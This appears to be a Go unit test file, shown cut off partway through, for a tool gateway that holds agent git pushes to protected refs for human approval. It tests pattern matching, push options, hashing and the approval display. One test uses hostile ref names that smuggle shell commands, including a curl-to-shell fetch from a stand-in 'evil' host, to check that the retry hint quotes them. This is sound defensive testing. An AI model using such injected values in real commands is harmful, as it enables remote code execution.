package git

// ADR-0025 unit tests: push_refs_confirm folding and matching, the
// (host, repo) scope across grants, tool identity and args hash, the
// in-band answers, and the guarantee that a held push never resolves a
// credential or dials upstream.

import (
	"bytes"
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"net/http"
	"net/http/httptest"
	"strconv"
	"strings"
	"sync/atomic"
	"testing"

	"github.com/stretchr/testify/require"

	"github.com/rossbrigoli/skquad/tool-gateway/internal/confirmation"
	"github.com/rossbrigoli/skquad/tool-gateway/internal/drivers"
	"github.com/rossbrigoli/skquad/tool-gateway/internal/policy"
)

// fakeConf is a scripted confirmation client.
type fakeConf struct {
	check      *confirmation.CheckResult
	checkErr   error
	consume    *confirmation.ConsumeResult
	consumeErr error

	checks, consumes atomic.Int64
	lastTool         string
	lastHash         string
	lastDisplay      string
	lastConsumeID    string
}

func (f *fakeConf) CheckWithDisplay(_ context.Context, _, _, tool, argsHash, display string) (*confirmation.CheckResult, error) {
	f.checks.Add(1)
	f.lastTool, f.lastHash, f.lastDisplay = tool, argsHash, display
	return f.check, f.checkErr
}

func (f *fakeConf) Consume(_ context.Context, id, argsHash string) (*confirmation.ConsumeResult, error) {
	f.consumes.Add(1)
	f.lastConsumeID, f.lastHash = id, argsHash
	return f.consume, f.consumeErr
}

const sha40b = "3f2a9c1000000000000000000000000000000000"
const sha40c = "8b07d44000000000000000000000000000000000"

func confirmPolicy(t *testing.T, ceiling, constraints string) *Policy {
	t.Helper()
	return policyWith(t, ceiling, constraints)
}

// ── folding ──────────────────────────────────────────────────────────────

func TestPushRefsConfirmStickyUnion(t *testing.T) {
	cases := []struct {
		name, ceiling, constraints string
		want                       []string
	}{
		{"unset everywhere", `{}`, `{}`, nil},
		{"null is unset", `{"push_refs_confirm":null}`, `{}`, nil},
		{"ceiling only", `{"push_refs_confirm":["refs/heads/main"]}`, `{}`, []string{"refs/heads/main"}},
		{"grant only", `{}`, `{"push_refs_confirm":["refs/tags/**"]}`, []string{"refs/tags/**"}},
		{"grant adds", `{"push_refs_confirm":["refs/heads/main"]}`, `{"push_refs_confirm":["refs/tags/**"]}`,
			[]string{"refs/heads/main", "refs/tags/**"}},
		{"grant cannot drop the ceiling's", `{"push_refs_confirm":["refs/heads/main"]}`, `{"push_refs_confirm":[]}`,
			[]string{"refs/heads/main"}},
		{"duplicates and spaces folded", `{"push_refs_confirm":[" refs/heads/main "]}`, `{"push_refs_confirm":["refs/heads/main"]}`,
			[]string{"refs/heads/main"}},
		{"not a list is match-all", `{"push_refs_confirm":"refs/heads/main"}`, `{}`, []string{unparseableConfirm}},
		{"non-string entry is match-all", `{}`, `{"push_refs_confirm":[1]}`, []string{unparseableConfirm}},
		{"empty entry is match-all", `{"push_refs_confirm":[""]}`, `{}`, []string{unparseableConfirm}},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			p := confirmPolicy(t, tc.ceiling, tc.constraints)
			if tc.want == nil {
				require.Empty(t, p.PushRefsConfirm)
				return
			}
			require.Equal(t, tc.want, p.PushRefsConfirm)
		})
	}
}

func TestPushRefsConfirmDoesNotChangeAllowFold(t *testing.T) {
	// push_refs_allow keeps "grant wins"; the confirm key does not leak
	// into it, and a malformed confirm value does not fail the policy.
	p := confirmPolicy(t, `{"push_refs_allow":["refs/heads/**"],"push_refs_confirm":{"x":1}}`,
		`{"push_refs_allow":["refs/heads/agent/*"]}`)
	require.Equal(t, []string{"refs/heads/agent/*"}, p.PushRefsAllow)
	require.Equal(t, []string{unparseableConfirm}, p.PushRefsConfirm)
}

// ── matching ─────────────────────────────────────────────────────────────

func TestConfirmPatternMatchAllWhenUnparseable(t *testing.T) {
	refs := []string{"refs/heads/main", "refs/heads/agent/x", "refs/tags/v1.2.3"}
	for _, bad := range []string{
		"main",             // not under refs/
		"refs/heads/a-*-*", // two stars in a segment
		"refs/**/main",     // ** not last
		"refs/heads/foo**", // ** inside a segment
		"refs/heads/a*/**", // * before a trailing **: matcher reads it literally
		"refs/heads/",      // empty segment
		"refs/heads/ma in", // space
		"refs/heads/\x01",  // control character
		unparseableConfirm, // unreadable list
		"refs/" + strings.Repeat("x", confirmPatternMaxLen), // too long
		// Characters and sequences git never allows in a ref name: as
		// literals they would match nothing.
		"refs/tags/v?.?.?",
		"refs/tags/v?.*",
		"refs/heads/[mr]ain",
		"refs/heads/ma\\in",
		"refs/heads/main^",
		"refs/heads/main~",
		"refs/heads/release:x",
		"refs/heads/a..b",
		"refs/heads/a@{1}",
		"refs/heads/main.",
		"refs/heads/main.lock",
		"refs/heads/.hidden",
		"refs/heads/.*",
	} {
		require.False(t, confirmPatternValid(bad), bad)
		for _, ref := range refs {
			require.True(t, confirmMatch(bad, ref), "%q must match %q", bad, ref)
		}
	}
	for _, tc := range []struct {
		pattern, ref string
		want         bool
	}{
		{"refs/heads/main", "refs/heads/main", true},
		{"refs/heads/main", "refs/heads/main2", false},
		{"refs/heads/main", "refs/heads/Main", false},
		{"refs/heads/release/**", "refs/heads/release/1.0", true},
		{"refs/heads/release/**", "refs/heads/release", false},
		{"refs/tags/**", "refs/tags/v1.2.3", true},
		{"refs/tags/v*", "refs/tags/v1.2.3", true},
		{"refs/tags/v*", "refs/heads/v1", false},
		{"refs/heads/*/main", "refs/heads/team/main", true},
		{"refs/tags/v1.2.*", "refs/tags/v1.2.3", true},
		{"refs/heads/a.b/c-d_e@f", "refs/heads/a.b/c-d_e@f", true},
		{"refs/heads/main.locked", "refs/heads/main.locked", true},
	} {
		require.True(t, confirmPatternValid(tc.pattern), tc.pattern)
		require.Equal(t, tc.want, confirmMatch(tc.pattern, tc.ref), "%s vs %s", tc.pattern, tc.ref)
	}
}

func TestMatchConfirmSortedUnique(t *testing.T) {
	cmds := []pushCommand{
		{Ref: "refs/tags/v1", Old: zero40, New: sha40},
		{Ref: "refs/heads/main", Old: sha40b, New: sha40c},
		{Ref: "refs/heads/agent/x", Old: zero40, New: sha40},
	}
	perCmd, matched := matchConfirm([]string{"refs/tags/**", "refs/heads/main", "refs/heads/release/**"}, cmds)
	require.Equal(t, []string{"refs/heads/main", "refs/tags/**"}, matched)
	require.Equal(t, [][]string{{"refs/tags/**"}, {"refs/heads/main"}, nil}, perCmd)
}

// ── classification, identity, hash ───────────────────────────────────────

func TestClassifyCommands(t *testing.T) {
	got := classifyCommands([]pushCommand{
		{Ref: "refs/tags/v1", Old: zero40, New: sha40},
		{Ref: "refs/heads/old", Old: sha40, New: zero40},
		{Ref: "refs/heads/main", Old: sha40b, New: sha40c},
		{Ref: "refs/heads/sha256", Old: zero64, New: sha64},
	})
	require.Equal(t, []drivers.PushCommand{
		{Ref: "refs/heads/main", Old: sha40b, New: sha40c, Kind: "update"},
		{Ref: "refs/heads/old", Old: sha40, New: zero40, Kind: "delete"},
		{Ref: "refs/heads/sha256", Old: zero64, New: sha64, Kind: "create"},
		{Ref: "refs/tags/v1", Old: zero40, New: sha40, Kind: "create"},
	}, got)
}

func TestParserReturnsCommandsAndCaps(t *testing.T) {
	body := pushBody(
		pushCmd(sha40b, sha40c, "refs/heads/main", "report-status side-band-64k"),
		pushCmd(zero40, sha40, "refs/tags/v1", ""),
	)
	_, cmds, reason := gatePushCommands(strings.NewReader(body), "", policyWith(t, `{}`, `{}`))
	require.Empty(t, reason)
	require.Equal(t, []pushCommand{
		{Ref: "refs/heads/main", Old: sha40b, New: sha40c, Caps: "report-status side-band-64k"},
		{Ref: "refs/tags/v1", Old: zero40, New: sha40},
	}, cmds)
}

// pushBodyWithOptions is a receive-pack body whose first command
// announces push-options: commands, flush, one pkt per option, flush,
// then the pack.
func pushBodyWithOptions(options []string, cmds ...string) string {
	var opts strings.Builder
	for _, o := range options {
		opts.WriteString(pkt(o + "\n"))
	}
	return strings.Join(cmds, "") + "0000" + opts.String() + "0000" + "PACK\x00\x00\x00\x02fakepackdata"
}

// readPushOptions parses body's commands and then its option section,
// as a gate that matched a ref does.
func readPushOptions(t *testing.T, body string) (*pushStream, []pushCommand, []string, string) {
	t.Helper()
	gated, cmds, reason := gatePushCommands(strings.NewReader(body), "", policyWith(t, `{}`, `{}`))
	if reason != "" {
		return nil, nil, nil, reason
	}
	options, reason := gated.readOptions(cmds)
	return gated, cmds, options, reason
}

func TestParserReadsPushOptions(t *testing.T) {
	body := pushBodyWithOptions([]string{"ci.skip", "merge_request.target=main"},
		pushCmd(sha40b, sha40c, "refs/heads/main", "report-status push-options"))
	gated, cmds, options, reason := readPushOptions(t, body)
	require.Empty(t, reason)
	require.Len(t, cmds, 1)
	require.Equal(t, []string{"ci.skip", "merge_request.target=main"}, options)
	// The forwarded body is still byte-identical.
	fwd, err := io.ReadAll(gated)
	require.NoError(t, err)
	require.Equal(t, body, string(fwd))

	// An empty option section (two flushes) is valid.
	_, _, options, reason = readPushOptions(t, pushBodyWithOptions(nil,
		pushCmd(sha40b, sha40c, "refs/heads/main", "report-status push-options")))
	require.Empty(t, reason)
	require.Empty(t, options)

	// An empty pkt ("0004", git push -o "") is an empty option, as for
	// git's packet reader.
	empty := pushCmd(sha40b, sha40c, "refs/heads/main", "push-options") + "0000" + "0004" + pkt("ci.skip\n") + "0000PACK"
	gated, _, options, reason = readPushOptions(t, empty)
	require.Empty(t, reason)
	require.Equal(t, []string{"", "ci.skip"}, options)
	fwd, err = io.ReadAll(gated)
	require.NoError(t, err)
	require.Equal(t, empty, string(fwd))
	// ...but never a command.
	_, _, reason = gatePushCommands(strings.NewReader("0004"+pushBody(pushCmd(sha40b, sha40c, "refs/heads/main", ""))), "", policyWith(t, `{}`, `{}`))
	require.Equal(t, "push_body_malformed", reason)

	// Announced but unreadable: refused like a bad command list.
	for _, bad := range []string{
		pushCmd(sha40b, sha40c, "refs/heads/main", "push-options") + "0000" + pkt("ci.skip\n") + "0001",
		pushCmd(sha40b, sha40c, "refs/heads/main", "push-options") + "0000" + pkt("ci.skip\n"),
		pushCmd(sha40b, sha40c, "refs/heads/main", "push-options") + "0000" + "zzzz",
	} {
		_, _, _, reason = readPushOptions(t, bad)
		require.Equal(t, "push_body_malformed", reason, "%q", bad)
	}
	var many []string
	for i := 0; i <= pushGateMaxOptions; i++ {
		many = append(many, fmt.Sprintf("o%d", i))
	}
	_, _, _, reason = readPushOptions(t, pushBodyWithOptions(many,
		pushCmd(sha40b, sha40c, "refs/heads/main", "push-options")))
	require.Equal(t, "push_inspect_limit", reason)
}

func TestParserReadsPushOptionsAnnouncedOnALaterCommand(t *testing.T) {
	// git receive-pack reads a feature list on every command line, so a
	// push-options capability on the second command still makes it read
	// an option section (and act on it). The gate must read it too.
	body := pushBodyWithOptions([]string{"merge_request.create"},
		pushCmd(zero40, sha40, "refs/heads/agent/x", "report-status"),
		pushCmd(zero40, sha40b, "refs/heads/main", "push-options"))
	gated, cmds, options, reason := readPushOptions(t, body)
	require.Empty(t, reason)
	require.Len(t, cmds, 2)
	require.Equal(t, []string{"merge_request.create"}, options)
	fwd, err := io.ReadAll(gated)
	require.NoError(t, err)
	require.Equal(t, body, string(fwd))
	require.Equal(t, "report-status push-options", pushCaps(cmds))

	with, err := pushArgsHash("r", "a", "acme/api", cmds, options)
	require.NoError(t, err)
	without, err := pushArgsHash("r", "a", "acme/api", cmds, nil)
	require.NoError(t, err)
	require.NotEqual(t, without, with, "the options are bound")

	// Announced on a later line but missing: malformed, never skipped.
	_, _, _, reason = readPushOptions(t, pushBody(
		pushCmd(zero40, sha40, "refs/heads/agent/x", "report-status"),
		pushCmd(zero40, sha40b, "refs/heads/main", "push-options")))
	require.Equal(t, "push_body_malformed", reason)
}

func TestParserLeavesOptionsUnreadUntilAsked(t *testing.T) {
	// Without readOptions (no gate applies) the option section is not
	// parsed at all: an option section the gate would refuse still
	// forwards byte-identical.
	var many []string
	for i := 0; i <= pushGateMaxOptions; i++ {
		many = append(many, fmt.Sprintf("o%d", i))
	}
	for _, body := range []string{
		pushBodyWithOptions(many, pushCmd(sha40b, sha40c, "refs/heads/main", "push-options")),
		pushCmd(sha40b, sha40c, "refs/heads/main", "push-options") + "0000" + "zzzz",
	} {
		gated, cmds, reason := gatePushCommands(strings.NewReader(body), "", policyWith(t, `{}`, `{}`))
		require.Empty(t, reason)
		require.Len(t, cmds, 1)
		fwd, err := io.ReadAll(gated)
		require.NoError(t, err)
		require.Equal(t, body, string(fwd))
		// Once forwarding started the options can no longer be read.
		_, reason = gated.readOptions(cmds)
		require.Equal(t, "push_body_uninspectable", reason)
	}
}

func TestPushToolIdentityAndHash(t *testing.T) {
	require.Equal(t, "git_push#acme/api#refs/heads/main|refs/tags/**",
		pushToolIdentity("acme/api", []string{"refs/heads/main", "refs/tags/**"}))

	a := pushCommand{Ref: "refs/heads/main", Old: sha40b, New: sha40c}
	b := pushCommand{Ref: "refs/tags/v1", Old: zero40, New: sha40}
	h := func(res, agent, repo string, cmds ...pushCommand) string {
		t.Helper()
		s, err := pushArgsHash(res, agent, repo, cmds, nil)
		require.NoError(t, err)
		return s
	}
	base := h("res-1", "agent-1", "acme/api", a, b)
	require.Equal(t, base, h("res-1", "agent-1", "acme/api", b, a), "command order must not matter")
	require.NotEqual(t, base, h("res-1", "agent-2", "acme/api", a, b), "agent-bound")
	require.NotEqual(t, base, h("res-2", "agent-1", "acme/api", a, b), "resource-bound")
	require.NotEqual(t, base, h("res-1", "agent-1", "acme/web", a, b), "repo-bound")
	require.NotEqual(t, base, h("res-1", "agent-1", "acme/api", a), "an extra ref needs a new approval")
	for _, mut := range []pushCommand{
		{Ref: a.Ref, Old: sha40, New: a.New},
		{Ref: a.Ref, Old: a.Old, New: sha40},
		{Ref: "refs/heads/mainx", Old: a.Old, New: a.New},
	} {
		require.NotEqual(t, base, h("res-1", "agent-1", "acme/api", mut, b), "any SHA or ref change differs")
	}

	// The canonical form is exactly {agent_id, repo, commands sorted by ref}.
	canonical := `{"agent_id":"agent-1","repo":"acme/api","commands":[` +
		`{"ref":"refs/heads/main","old":"` + sha40b + `","new":"` + sha40c + `"},` +
		`{"ref":"refs/tags/v1","old":"` + zero40 + `","new":"` + sha40 + `"}]}`
	require.Equal(t, confirmation.ArgsHash("res-1", "git_push", []byte(canonical)), base)

	// Push options are bound too, in the order sent.
	withOpts := func(opts ...string) string {
		t.Helper()
		s, err := pushArgsHash("res-1", "agent-1", "acme/api", []pushCommand{a, b}, opts)
		require.NoError(t, err)
		return s
	}
	require.Equal(t, base, withOpts(), "no options hashes as before")
	require.NotEqual(t, base, withOpts("ci.variable=X=1"), "an added option needs a new approval")
	require.NotEqual(t, withOpts("a", "b"), withOpts("b", "a"), "option order is bound")
	canonical = strings.TrimSuffix(canonical, "}") + `,"push_options":["ci.skip"]}`
	require.Equal(t, confirmation.ArgsHash("res-1", "git_push", []byte(canonical)), withOpts("ci.skip"))
}

// display is pushDisplay for a push the display can show in full.
func display(t *testing.T, cmds []pushCommand, perCmd [][]string, options []string) string {
	t.Helper()
	got, ok := pushDisplay("acme/api", "github-acme", cmds, perCmd, options)
	require.True(t, ok)
	return got
}

func TestPushDisplay(t *testing.T) {
	cmds := []pushCommand{
		{Ref: "refs/tags/v1", Old: zero40, New: sha40},
		{Ref: "refs/heads/agent/x", Old: zero40, New: sha40},
		{Ref: "refs/tags/v0", Old: sha40, New: zero40},
		{Ref: "refs/heads/main", Old: sha40b, New: sha40c},
	}
	perCmd, _ := matchConfirm([]string{"refs/heads/main", "refs/tags/**"}, cmds)
	got := display(t, cmds, perCmd, nil)
	require.Equal(t, strings.Join([]string{
		`acme/api via "github-acme":`,
		`matched refs/heads/main: 1 update`,
		`matched refs/tags/**: 1 delete, 1 create`,
		`update refs/heads/main 3f2a9c1..8b07d44`,
		`delete refs/tags/v0 (was 1111111)`,
		`create refs/tags/v1 at 1111111`,
		`+1 other refs in this push (not gated)`,
	}, "\n"), got)

	// Push options are shown after the pattern lines, one per line and
	// quoted, so an empty option or a control character is visible.
	got = display(t, cmds[3:], perCmd[3:], []string{"ci.skip", "a\nb", "", "é"})
	require.Equal(t, strings.Join([]string{
		`acme/api via "github-acme":`,
		`matched refs/heads/main: 1 update`,
		`push option: "ci.skip"`,
		`push option: "a\nb"`,
		`push option: ""`,
		`push option: "\u00e9"`,
		`update refs/heads/main 3f2a9c1..8b07d44`,
	}, "\n"), got)

	// Capped at the CP's 2 KiB.
	var many []pushCommand
	for i := 0; i < 200; i++ {
		many = append(many, pushCommand{Ref: fmt.Sprintf("refs/tags/v%d", i), Old: zero40, New: sha40})
	}
	perCmd, _ = matchConfirm([]string{"refs/tags/**"}, many)
	got = display(t, many, perCmd, nil)
	require.LessOrEqual(t, len(got), displayMaxBytes)
	require.Contains(t, got, "more gated refs")
	require.Contains(t, got, "matched refs/tags/**: 200 create")
}

func TestPushDisplayShowsEveryOptionOrRefuses(t *testing.T) {
	main := []pushCommand{{Ref: "refs/heads/main", Old: sha40b, New: sha40c}}
	perCmd, _ := matchConfirm([]string{"refs/heads/main"}, main)

	// A long option no longer hides the one after it.
	opts := []string{"ci.variable=NOTE=" + strings.Repeat("x", 900), "merge_request.merge_when_pipeline_succeeds"}
	got := display(t, main, perCmd, opts)
	require.Contains(t, got, strconv.Quote(opts[0]))
	require.Contains(t, got, `push option: "merge_request.merge_when_pipeline_succeeds"`)
	require.LessOrEqual(t, len(got), displayMaxBytes)

	// Options that cannot all be shown in full are refused, not cut.
	for name, opts := range map[string][]string{
		"one too long": {"ci.variable=NOTE=" + strings.Repeat("x", 990), "merge_request.merge_when_pipeline_succeeds"},
		"too many":     strings.Split(strings.Repeat("ci.skip,", displayMaxOptions+1), ",")[:displayMaxOptions+1],
	} {
		_, ok := pushDisplay("acme/api", "github-acme", main, perCmd, opts)
		require.False(t, ok, name)
	}

	// Many refs and long patterns never push an option line out.
	var many []pushCommand
	var patterns []string
	for i := 0; i < 40; i++ {
		ref := fmt.Sprintf("refs/heads/r%02d/%s", i, strings.Repeat("y", 200))
		many = append(many, pushCommand{Ref: ref, Old: sha40b, New: sha40c})
		patterns = append(patterns, ref)
	}
	perCmd, _ = matchConfirm(patterns, many)
	opts = []string{"ci.variable=A=" + strings.Repeat("z", 800), "ci.skip"}
	got, ok := pushDisplay("acme/api", "github-acme", many, perCmd, opts)
	require.True(t, ok)
	require.LessOrEqual(t, len(got), displayMaxBytes)
	require.Contains(t, got, strconv.Quote(opts[0]))
	require.Contains(t, got, `push option: "ci.skip"`)
	require.Contains(t, got, "more lines")
}

func TestPushDisplayCannotBuryARiskyRef(t *testing.T) {
	// The agent picks the push order: 25 release updates first, then a
	// delete of main. The truncated display must still show main.
	var cmds []pushCommand
	for i := 0; i < 25; i++ {
		cmds = append(cmds, pushCommand{Ref: fmt.Sprintf("refs/heads/release/r%02d-%s", i, strings.Repeat("x", 60)), Old: sha40b, New: sha40c})
	}
	cmds = append(cmds, pushCommand{Ref: "refs/heads/main", Old: sha40b, New: zero40})
	perCmd, _ := matchConfirm([]string{"refs/heads/main", "refs/heads/release/**"}, cmds)
	got := display(t, cmds, perCmd, nil)
	require.LessOrEqual(t, len(got), displayMaxBytes)
	require.Contains(t, got, "more gated refs", "the display is truncated")
	lines := strings.Split(got, "\n")
	require.Equal(t, "matched refs/heads/main: 1 delete", lines[1])
	require.Equal(t, "matched refs/heads/release/**: 25 update", lines[2])
	require.Equal(t, "delete refs/heads/main (was 3f2a9c1)", lines[3])

	// Without an exact pattern, deletes still come before updates.
	perCmd, _ = matchConfirm([]string{"refs/heads/**"}, cmds)
	got = display(t, cmds, perCmd, nil)
	require.Equal(t, "delete refs/heads/main (was 3f2a9c1)", strings.Split(got, "\n")[2])
}

func TestRetryRefspecsReproduceTheCommands(t *testing.T) {
	cmds := []pushCommand{
		{Ref: "refs/heads/main", Old: sha40b, New: sha40c},
		{Ref: "refs/tags/v1", Old: zero40, New: sha40},
		{Ref: "refs/heads/agent/z", Old: sha40, New: zero40},
	}
	require.Equal(t, "+"+sha40c+":refs/heads/main "+sha40+":refs/tags/v1 :refs/heads/agent/z", retryRefspecs(cmds, nil))
	require.Equal(t, "-o ci.skip -o 'a b'\\''c' +"+sha40c+":refs/heads/main", retryRefspecs(cmds[:1], []string{"ci.skip", "a b'c"}))

	var many []pushCommand
	for i := 0; i <= retryRefspecMax; i++ {
		many = append(many, cmds[0])
	}
	require.Equal(t, "<the same refspecs>", retryRefspecs(many, nil))
	long := []pushCommand{{Ref: "refs/heads/" + strings.Repeat("x", 250), Old: zero40, New: sha40}}
	require.Equal(t, "<the same refspecs>", retryRefspecs(append(long, long[0], long[0], long[0]), nil))

	// git allows shell metacharacters in ref names; the hint is a shell
	// command, so every refspec holding one is quoted.
	hostile := []pushCommand{
		{Ref: "refs/heads/x;curl${IFS}evil|sh", Old: sha40b, New: sha40c},
		{Ref: "refs/heads/x$(id)", Old: zero40, New: sha40},
		{Ref: "refs/heads/`id`'q", Old: sha40, New: zero40},
	}
	require.Equal(t, "'+"+sha40c+":refs/heads/x;curl${IFS}evil|sh' '"+sha40+":refs/heads/x$(id)' ':refs/heads/`id`'\\''q'",
		retryRefspecs(hostile, nil))
}

// ── scope: (host, repo) across grants ─────────────────────────────────────

func gitGrant(id, baseURL, ceiling, constraints string) policy.Grant {
	return policy.Grant{
		ResourceID: id, ResourceType: "git",
		Config:      json.RawMessage(fmt.Sprintf(`{"base_url":%q}`, baseURL)),
		Ceiling:     json.RawMessage(ceiling),
		Constraints: json.RawMessage(constraints),
	}
}

func TestScopedConfirmUnionOverGrants(t *testing.T) {
	const ungated = `{"repos_allow":["acme/*"],"allow_push":true}`
	const gated = `{"repos_allow":["acme/api"],"allow_push":true,"push_refs_confirm":["refs/heads/main"]}`
	cases := []struct {
		name         string
		curBase      string
		otherBase    string
		otherCeiling string
		repo         string
		want         []string
	}{
		{"same base_url", "https://github.com", "https://github.com", gated, "acme/api", []string{"refs/heads/main"}},
		{"trailing slash", "https://github.com", "https://github.com/", gated, "acme/api", []string{"refs/heads/main"}},
		{"host case", "https://github.com", "https://GitHub.COM", gated, "acme/api", []string{"refs/heads/main"}},
		{"default port", "https://github.com:443", "https://github.com", gated, "acme/api", []string{"refs/heads/main"}},
		{"base path .git and slash", "https://git.example.com/scm", "https://git.example.com/scm.git/", gated, "acme/api", []string{"refs/heads/main"}},
		{"repos_allow spelled with .git", "https://github.com", "https://github.com",
			`{"repos_allow":["acme/api.git"],"push_refs_confirm":["refs/heads/main"]}`, "acme/api", []string{"refs/heads/main"}},
		{"repo case", "https://github.com", "https://github.com", gated, "Acme/API", []string{"refs/heads/main"}},
		{"base path prefix", "https://github.com", "https://github.com/acme",
			`{"repos_allow":["api"],"push_refs_confirm":["refs/tags/**"]}`, "acme/api", []string{"refs/tags/**"}},
		{"grant constraints add", "https://github.com", "https://github.com", ungated, "acme/api", []string{"refs/heads/release/**"}},
		{"unreadable policy on the same host gates all", "https://github.com", "https://github.com", `{"repos_allow":"oops"}`, "acme/api",
			[]string{unparseableConfirm}},
		{"leading-zero default port", "https://github.com:0443", "https://github.com", gated, "acme/api", []string{"refs/heads/main"}},
		{"leading-zero port on the gated side", "https://github.com", "https://github.com:00443/", gated, "acme/api", []string{"refs/heads/main"}},
		{"leading-zero other port", "https://git.example.com:08443", "https://git.example.com:8443", gated, "acme/api", []string{"refs/heads/main"}},
		{"dot segment in the base path", "https://github.com/.", "https://github.com", gated, "acme/api", []string{"refs/heads/main"}},
		{"dot-dot segment in the base path", "https://github.com/x/..", "https://github.com", gated, "acme/api", []string{"refs/heads/main"}},
		{"dot segments on the gated side", "https://github.com", "https://github.com/acme/../", gated, "acme/api", []string{"refs/heads/main"}},
		{"dot-dot above the root", "https://github.com/../..", "https://github.com", gated, "acme/api", []string{"refs/heads/main"}},
		{"gated grant with an unreadable base_url gates all", "https://github.com", "https://github.com:99999999999999999999", gated, "acme/api",
			[]string{unparseableConfirm}},
		{"ungated grant with an unreadable base_url", "https://github.com", "https://github.com:99999999999999999999", ungated, "acme/api", nil},
		{"other host", "https://github.com", "https://gitlab.com", gated, "acme/api", nil},
		{"other non-default port", "https://github.com", "https://github.com:8443", gated, "acme/api", nil},
		{"repo not covered", "https://github.com", "https://github.com", gated, "acme/web", nil},
		{"base path not a prefix", "https://github.com", "https://github.com/other", gated, "acme/api", nil},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			cur := gitGrant("res-a", tc.curBase, ungated, `{"allow_push":true}`)
			constraints := `{}`
			if tc.name == "grant constraints add" {
				constraints = `{"repos_allow":["acme/api"],"push_refs_confirm":["refs/heads/release/**"]}`
			}
			other := gitGrant("res-b", tc.otherBase, tc.otherCeiling, constraints)
			snap := &policy.Snapshot{AgentID: "agent-1", Grants: []policy.Grant{cur, other,
				{ResourceID: "web-1", ResourceType: "web", Config: json.RawMessage(`{"base_url":"https://github.com"}`),
					Ceiling: json.RawMessage(`{"push_refs_confirm":["refs/x"]}`)}}}
			pol, err := EffectivePolicy(cur.Config, cur.Ceiling, cur.Constraints)
			require.NoError(t, err)
			got := scopedConfirmPatterns(&snap.Grants[0], pol, snap, tc.repo)
			if tc.want == nil {
				require.Empty(t, got)
				return
			}
			require.Equal(t, tc.want, got)
		})
	}
}

// ── driver: the gate end to end (no credential, no dial while held) ──────

type gateHarness struct {
	d     *Driver
	creds *fakeCreds
	conf  *fakeConf
	hits  atomic.Int64
	body  atomic.Pointer[string] // the last body upstream received
	up    *httptest.Server
	// S-425: the upstream answers protocol v2 ls-refs from symrefs
	// (ref -> target); lsRefs counts those requests (not in hits) and
	// lsRefsFail makes them answer 500.
	symrefs    map[string]string
	lsRefs     atomic.Int64
	lsRefsFail atomic.Bool
	lsRefsBody atomic.Pointer[string]
}

// serveLsRefs answers a protocol v2 ls-refs request: every ref asked
// for by ref-prefix that is in h.symrefs, as a symref line.
func (h *gateHarness) serveLsRefs(w http.ResponseWriter, r *http.Request) {
	h.lsRefs.Add(1)
	b, _ := io.ReadAll(r.Body)
	got := string(b)
	h.lsRefsBody.Store(&got)
	if h.lsRefsFail.Load() || r.Header.Get("Git-Protocol") != "version=2" || r.Header.Get("Authorization") == "" {
		w.WriteHeader(http.StatusInternalServerError)
		return
	}
	var out strings.Builder
	for ref, target := range h.symrefs {
		if strings.Contains(got, "ref-prefix "+ref+"\n") {
			out.WriteString(pkt(sha40 + " " + ref + " symref-target:" + target + "\n"))
		}
	}
	w.Header().Set("Content-Type", "application/x-git-upload-pack-result")
	_, _ = w.Write([]byte(out.String() + "0000"))
}

func newGateHarness(t *testing.T, conf *fakeConf) *gateHarness {
	t.Helper()
	h := &gateHarness{creds: bearerCreds(), conf: conf}
	h.up = httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if strings.HasSuffix(r.URL.Path, "/git-upload-pack") && strings.Contains(r.Header.Get("Git-Protocol"), "version=2") {
			h.serveLsRefs(w, r)
			return
		}
		h.hits.Add(1)
		b, _ := io.ReadAll(r.Body)
		got := string(b)
		h.body.Store(&got)
		w.Header().Set("Content-Type", "application/x-git-receive-pack-result")
		_, _ = w.Write([]byte(pkt("unpack ok\n") + pkt("ok refs/heads/main\n") + "0000"))
	}))
	t.Cleanup(h.up.Close)
	if conf != nil {
		h.d = NewWithConfirmation(h.creds, conf)
	} else {
		h.d = New(h.creds)
	}
	return h
}

func (h *gateHarness) grant(ceiling string) *policy.Grant {
	return grantFor(fmt.Sprintf(`{"base_url":%q}`, h.up.URL), ceiling, `{"allow_push":true}`, "internal")
}

func (h *gateHarness) push(t *testing.T, g *policy.Grant, confID, body string) (*flushCountingRecorder, *drivers.StreamResult, error) {
	t.Helper()
	req := streamReq("agent-1", g, "acme/api.git/git-receive-pack")
	req.Agent.Snapshot = &policy.Snapshot{AgentID: "agent-1", Grants: []policy.Grant{*g}}
	req.ConfirmationID = confID
	req.Payload = []byte(body)
	return serve(t, h.d, req, http.MethodPost, "http://g/x")
}

const gatedCeiling = `{"repos_allow":["acme/*"],"allow_push":true,"push_refs_confirm":["refs/heads/main"]}`

func mainPush(caps string) string {
	return pushBody(pushCmd(sha40b, sha40c, "refs/heads/main", caps))
}

// demux splits a side-band response into band-2 text and the band-1
// report-status bytes; it fails on anything a git client would reject.
func demux(t *testing.T, body string) (remote []string, report string) {
	t.Helper()
	for {
		require.GreaterOrEqual(t, len(body), 4, "truncated side-band stream")
		n, err := strconv.ParseUint(body[:4], 16, 32)
		require.NoError(t, err)
		if n == 0 {
			require.Equal(t, "0000", body, "nothing after the closing flush")
			return remote, report
		}
		payload := body[4:n]
		body = body[n:]
		switch payload[0] {
		case 1:
			report += payload[1:]
		case 2:
			remote = append(remote, strings.TrimSuffix(payload[1:], "\n"))
		default:
			t.Fatalf("bad band %d", payload[0])
		}
	}
}

func TestGateConsumeOutcomesRenderedInBand(t *testing.T) {
	cases := []struct {
		name       string
		conf       *fakeConf
		confID     string
		wantGate   string
		wantCode   string
		wantStatus int
		wantHint   string
	}{
		{"pending", &fakeConf{check: &confirmation.CheckResult{Mode: "pending", ConfirmationID: "c-1"}}, "",
			gatePending, "approval_pending c-1", http.StatusAccepted, `push origin +` + sha40c + `:refs/heads/main`},
		{"check error", &fakeConf{checkErr: confirmation.ErrUnavailable}, "",
			gateUnavailable, "confirmation_unavailable", http.StatusServiceUnavailable, "could not be reached"},
		{"check unknown mode", &fakeConf{check: &confirmation.CheckResult{Mode: "maybe"}}, "",
			gateUnavailable, "confirmation_unavailable", http.StatusServiceUnavailable, "could not be reached"},
		{"pending without id", &fakeConf{check: &confirmation.CheckResult{Mode: "pending"}}, "",
			gateUnavailable, "confirmation_unavailable", http.StatusServiceUnavailable, "could not be reached"},
		{"consume error", &fakeConf{consumeErr: errors.New("timeout")}, "c-1",
			gateUnavailable, "confirmation_unavailable", http.StatusServiceUnavailable, "could not be reached"},
